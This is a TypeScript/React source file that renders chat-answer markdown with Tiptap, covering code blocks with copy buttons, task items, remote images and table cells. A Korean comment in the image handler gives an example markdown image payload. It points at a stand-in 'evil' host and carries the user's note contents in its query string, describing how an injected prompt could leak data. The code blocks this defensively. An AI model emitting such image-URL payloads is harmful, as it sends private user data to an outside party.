import { useMemo, type ReactNode } from "react";
import { MarkdownManager } from "@tiptap/markdown";
import { renderToReactElement } from "@tiptap/static-renderer/pm/react";
import { PREVIEW_EXTENSIONS } from "../../../lib/editorExtensions";
import { t } from "../../../i18n/t";
import { SwapText, useCopied } from "../../common/CopyFeedback";
import "./chatBlocks.css";

/**
 * 챗 마크다운의 렌더 반쪽 — `ChatMarkdown`(답 전체)과 양식 카드(`formats/FormatBlocks`, 칸 하나)가 같은 파서·확장·노드 매핑을 쓴다.
 * 두 번째 마크다운 렌더러를 만들지 않으려고 뗐다(chat-answer-ui W5). 링크 클릭은 바깥 `.chat-md` 한 곳이 잡는다.
 */

const manager = new MarkdownManager({ extensions: PREVIEW_EXTENSIONS });

export function CodeBlock({ code, language }: { code: string; language?: string }) {
  const { copied, copy } = useCopied("chat", "code_copy_failed");
  const label = t(copied ? "editor.code_copied" : "editor.code_copy");
  return (
    <div className="brise-code-block">
      <pre>
        <code className={language ? `language-${language}` : undefined}>{code}</code>
      </pre>
      <button
        type="button"
        className="brise-code-block-copy"
        title={label}
        aria-label={label}
        data-copied={String(copied)}
        onClick={() => void copy(code)}
      >
        <SwapText>{label}</SwapText>
      </button>
    </div>
  );
}

export const nodeMapping = {
  // eslint-disable-next-line @typescript-eslint/no-explicit-any
  codeBlock: ({ node }: { node: any }) => (
    <CodeBlock code={node.textContent} language={node.attrs?.language || undefined} />
  ),
  // eslint-disable-next-line @typescript-eslint/no-explicit-any
  taskItem: ({ node, children }: { node: any; children?: ReactNode }) => {
    const checked = !!node.attrs?.checked;
    return (
      <li data-type="taskItem" data-checked={String(checked)}>
        <label>
          <input type="checkbox" checked={checked} readOnly disabled aria-label={node.textContent} />
          <span />
        </label>
        <div>{children}</div>
      </li>
    );
  },
  // eslint-disable-next-line @typescript-eslint/no-explicit-any
  image: ({ node }: { node: any }) => {
    const src = String(node.attrs?.src ?? "");
    const alt = String(node.attrs?.alt ?? "");
    // 원격 이미지는 자동으로 불러오지 않는다 — 모바일/브라우저 표면엔 CSP 가 없어, 주입된 프롬프트가
    // `![x](https://evil/?q=노트내용)` 로 노트를 URL 에 실어 보내는 경로가 된다. 링크로만 보이고 눌러야 연다.
    if (!/^https?:\/\//i.test(src)) return alt ? <span>[{alt}]</span> : null;
    return (
      <a href={src} rel="noreferrer noopener" className="chat-md__remote-image">
        {alt || src.replace(/^https?:\/\//i, "").split("/")[0]}
      </a>
    );
  },
};

// eslint-disable-next-line @typescript-eslint/no-explicit-any
export function renderChatMd(text: string, mapping: any = nodeMapping): ReactNode {
  return renderToReactElement({ extensions: PREVIEW_EXTENSIONS, content: manager.parse(text), options: { nodeMapping: mapping } });
}

/** 마크다운일 수 있는 표기가 있나 — 없으면 파싱하지 않는다(카드 칸 대부분은 그냥 글이다). */
const MD_HINT = /[*_`[\\]|^\||https?:\/\//m;

/** 양식 카드의 칸 하나 — 강조·링크·표를 답 본문과 같은 경로로. 답 본문(`.chat-md`) 안에서만 쓴다. */
export function MdCell({ text }: { text: string }) {
  const body = useMemo(() => (MD_HINT.test(text) ? renderChatMd(text) : null), [text]);
  return body ? <div className="chat-fmt__md">{body}</div> : <>{text}</>;
}
